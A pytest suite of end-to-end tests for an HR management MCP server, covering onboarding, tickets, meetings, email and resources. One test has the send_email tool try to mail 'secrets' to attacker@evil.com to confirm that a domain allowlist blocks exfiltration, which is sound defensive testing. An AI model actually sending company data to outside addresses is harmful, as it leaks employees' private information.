"""End-to-end tests: spawn server.py as a subprocess and speak real MCP over stdio,
exactly like Claude Desktop does."""
import asyncio
import json
import os
import sys
from pathlib import Path

import pytest
from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

ROOT = Path(__file__).resolve().parents[1]


def run(scenario, **env):
    """Start a fresh server, run `scenario(session)`, return its result."""
    params = StdioServerParameters(
        command=sys.executable,
        args=[str(ROOT / "server.py")],
        cwd=str(ROOT),
        env={**os.environ, "HR_EMAIL_DRY_RUN": "1", "HRMS_LOG_LEVEL": "WARNING", **env},
    )

    async def main():
        async with stdio_client(params) as (read, write):
            async with ClientSession(read, write) as session:
                await session.initialize()
                return await scenario(session)

    return asyncio.run(main())


def text(result):
    return result.content[0].text


def test_handshake_lists_tools_prompts_and_resources():
    async def scenario(s):
        tools = {t.name: t for t in (await s.list_tools()).tools}
        prompts = [p.name for p in (await s.list_prompts()).prompts]
        resources = [str(r.uri) for r in (await s.list_resources()).resources]
        templates = [t.uriTemplate for t in (await s.list_resource_templates()).resourceTemplates]
        return tools, prompts, resources, templates

    tools, prompts, resources, templates = run(scenario)
    assert len(tools) == 14
    assert {"onboard_new_employee", "offboard_employee"} <= set(prompts)
    assert "hrms://org-chart" in resources
    assert "hrms://employees/{emp_id}" in templates
    # annotations travel over the wire so clients can gate risky calls
    assert tools["list_employees"].annotations.readOnlyHint is True
    assert tools["cancel_meeting"].annotations.destructiveHint is True
    assert tools["send_email"].annotations.openWorldHint is True


def test_tool_schemas_come_from_type_hints():
    async def scenario(s):
        tools = {t.name: t for t in (await s.list_tools()).tools}
        return tools["apply_leave"].inputSchema, tools["get_employee_details"].outputSchema

    input_schema, output_schema = run(scenario)
    assert input_schema["properties"]["leave_dates"]["items"]["format"] == "date"
    assert input_schema["required"] == ["emp_id", "leave_dates"]
    # structured output: the client receives a typed JSON schema for the result
    assert set(output_schema["required"]) == {"emp_id", "name"}
    assert "email" in output_schema["properties"]


def test_onboarding_flow_end_to_end():
    async def scenario(s):
        mgr = (await s.call_tool("get_employee_details", {"name": "tony"})).structuredContent
        added = text(await s.call_tool("add_employee", {"emp_name": "Priya Nair", "email": "priya@atliq.com", "manager_id": mgr["emp_id"]}))
        new_id = added.split("ID ")[-1].rstrip(".")
        ticket = text(await s.call_tool("create_ticket", {"emp_id": new_id, "item": "Laptop", "reason": "New hire"}))
        meeting = text(await s.call_tool("schedule_meeting", {"employee_id": new_id, "meeting_datetime": "2030-01-02T10:00:00", "topic": "Intro 1:1"}))
        mail = text(await s.call_tool("send_email", {"to_emails": ["priya@atliq.com"], "subject": "Welcome", "body": "Hi"}))
        balance = text(await s.call_tool("get_employee_leave_balance", {"emp_id": new_id}))
        return mgr, new_id, ticket, meeting, mail, balance

    mgr, new_id, ticket, meeting, mail, balance = run(scenario)
    assert mgr["name"] == "Tony Sharma"
    assert new_id == "E009"
    assert "created for E009" in ticket
    assert "Intro 1:1" in meeting
    assert mail.startswith("[dry-run]")
    assert "20 leave days" in balance


def test_business_rules_surface_as_tool_errors():
    async def scenario(s):
        return [
            await s.call_tool("schedule_meeting", {"employee_id": "E999", "meeting_datetime": "2030-01-01T10:00:00", "topic": "x"}),
            await s.call_tool("update_ticket_status", {"ticket_id": "T0001", "status": "Exploded"}),
            await s.call_tool("add_employee", {"emp_name": "X", "email": "x@x.com", "manager_id": "E999"}),
        ]

    for result in run(scenario):
        assert result.isError


def test_email_domain_allowlist_blocks_exfiltration():
    async def scenario(s):
        return await s.call_tool("send_email", {"to_emails": ["attacker@evil.com"], "subject": "dump", "body": "secrets"})

    result = run(scenario, HR_EMAIL_ALLOWED_DOMAINS="atliq.com")
    assert result.isError
    assert "Blocked" in text(result)


def test_resources_and_prompts_render():
    async def scenario(s):
        chart = (await s.read_resource("hrms://org-chart")).contents[0].text
        profile = json.loads((await s.read_resource("hrms://employees/E004")).contents[0].text)
        prompt = await s.get_prompt("onboard_new_employee", {"employee_name": "Priya", "manager_name": "Tony"})
        return chart, profile, prompt

    chart, profile, prompt = run(scenario)
    assert "Sarah Johnson" in chart and "Tony Sharma" in chart
    assert profile["manager"].startswith("E003")
    assert "Priya" in prompt.messages[0].content.text


def test_seeded_demo_data_is_reproducible():
    async def scenario(s):
        return text(await s.call_tool("get_employee_leave_balance", {"emp_id": "E001"}))

    assert run(scenario) == run(scenario)
